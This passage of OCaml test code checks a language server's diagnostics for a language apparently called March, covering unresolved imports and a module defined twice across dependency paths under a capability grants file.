  let file = Filename.concat dir "m.march" in
  let src = "mod M do\n  import Nope\n  fn f() : Int do 1 end\nend\n" in
  let oc = open_out file in output_string oc src; close_out oc;
  let a = An.analyse ~filename:file ~src in
  Alcotest.(check bool) "import_unresolved published" true
    (List.exists (fun s -> contains_sub s "Module `Nope` not found") (diag_strings a))

let test_resolver_dep_module_conflict_shown () =
  let base = Filename.temp_dir "march_lsp_depconf_" "" in
  let mk rel = let p = Filename.concat base rel in Sys.mkdir p 0o755; p in
  let write path content = let oc = open_out path in output_string oc content; close_out oc in
  let app_lib = mk "app_lib" and weather = mk "weather" and entry_dir = mk "entry" in
  let wsrc = "mod Weather do\n  fn forecast() : String do \"sun\" end\nend\n" in
  write (Filename.concat app_lib "weather.march") wsrc;
  write (Filename.concat weather "weather.march") wsrc;
  let grants = Filename.concat base "grants" in
  write grants (Printf.sprintf "weather\t%s\tforge.toml:3\tIO.Console\n" weather);
  let file = Filename.concat entry_dir "main.march" in
  let src = "mod Main do\n  fn f() : String do Weather.forecast() end\nend\n" in
  write file src;
  let get v = Sys.getenv_opt v in
  let saved = [ ("MARCH_LIB_PATH", get "MARCH_LIB_PATH"); ("MARCH_DEP_GRANTS", get "MARCH_DEP_GRANTS") ] in
  let restore () =
    List.iter (fun (k, v) -> Unix.putenv k (Option.value ~default:"" v)) saved in
  (* The server activates the grants file at startup (lsp/bin/main.ml);
     this test activates it the same way. *)
  let module G = March_caps.Dep_grants in
  let restore () = restore (); G.set_active [] in
  Fun.protect ~finally:restore (fun () ->
      Unix.putenv "MARCH_LIB_PATH" (app_lib ^ ":" ^ weather);
      Unix.putenv "MARCH_DEP_GRANTS" grants;
      (match G.load_file () with
       | Ok (gs, edges) -> G.set_active ~edges gs
       | Error (msg, _) -> Alcotest.failf "grants file: %s" msg);
      let a = An.analyse ~filename:file ~src in
      let conflicts =
        List.filter (fun s -> contains_sub s "dep_module_conflict" || contains_sub s "defined twice")
          (diag_strings a) in
      if conflicts = [] then
        Alcotest.failf "no dep_module_conflict; diagnostics: %s" (String.concat " || " (diag_strings a));
      Alcotest.(check bool) "its place in the dependency is a note" true
        (List.exists (fun s -> contains_sub s "note: at ") conflicts))
